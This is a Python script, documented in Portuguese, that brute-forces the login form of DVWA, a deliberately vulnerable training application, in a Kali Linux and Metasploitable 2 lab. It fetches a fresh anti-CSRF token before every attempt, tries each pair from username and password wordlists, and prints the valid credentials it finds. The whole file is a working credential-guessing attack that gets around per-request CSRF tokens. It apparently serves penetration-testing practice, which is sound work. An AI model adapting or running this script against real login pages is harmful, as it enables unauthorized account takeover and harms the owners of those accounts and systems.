"""
dvwa_bruteforce.py

Script de forca bruta contra o formulario de login do DVWA (Damn Vulnerable
Web Application), feito para o laboratorio Kali Linux + Metasploitable 2.

Por que este script existe:
Ferramentas como Medusa e Hydra, usadas em linha de comando simples, nao
conseguem capturar o token anti-CSRF que o DVWA gera a cada carregamento da
pagina de login. Sem esse token, o servidor rejeita a tentativa e a resposta
pode nao conter a palavra "Login failed", fazendo a ferramenta marcar
tentativas invalidas como "sucesso" (falso positivo). Este script resolve
isso pegando um token novo antes de cada tentativa.

Uso:
    python3 dvwa_bruteforce.py

Pre-requisitos:
    pip install requests beautifulsoup4
"""

import requests
from bs4 import BeautifulSoup

# ---------------------------------------------------------------------------
# Configuracoes do laboratorio - ajuste o IP conforme o seu ambiente
# ---------------------------------------------------------------------------
TARGET = "http://192.168.56.101/dvwa"
LOGIN_URL = f"{TARGET}/login.php"
USERS_FILE = "../wordlists/users.txt"
PASS_FILE = "../wordlists/pass.txt"


def get_token_and_cookie(session):
    """Carrega a pagina de login e extrai o token CSRF atual + cookie PHPSESSID."""
    resp = session.get(LOGIN_URL)
    soup = BeautifulSoup(resp.text, "html.parser")
    token_input = soup.find("input", {"name": "user_token"})
    if token_input is None:
        return None
    return token_input["value"]


def try_login(username, password):
    """Tenta um login e retorna True se tiver sucesso."""
    session = requests.Session()
    token = get_token_and_cookie(session)
    if token is None:
        print("[!] Nao foi possivel obter o token CSRF. A pagina mudou de layout?")
        return False

    data = {
        "username": username,
        "password": password,
        "Login": "Login",
        "user_token": token,
    }
    resp = session.post(LOGIN_URL, data=data)

    # Quando o login funciona, o DVWA redireciona para index.php
    # e a resposta final nao contem mais o formulario de login.
    if "login.php" not in resp.url and "Login failed" not in resp.text:
        return True
    return False


def main():
    with open(USERS_FILE) as f:
        users = [u.strip() for u in f if u.strip()]
    with open(PASS_FILE) as f:
        passwords = [p.strip() for p in f if p.strip()]

    print(f"[*] Alvo: {LOGIN_URL}")
    print(f"[*] Testando {len(users)} usuarios x {len(passwords)} senhas...\n")

    found = []
    for user in users:
        for pwd in passwords:
            ok = try_login(user, pwd)
            status = "SUCESSO" if ok else "falhou"
            print(f"    tentando {user}:{pwd} -> {status}")
            if ok:
                found.append((user, pwd))

    print("\n[*] Resultado final:")
    if found:
        for user, pwd in found:
            print(f"    [+] Login valido encontrado: {user}:{pwd}")
    else:
        print("    Nenhum login valido encontrado com as wordlists usadas.")


if __name__ == "__main__":
    main()
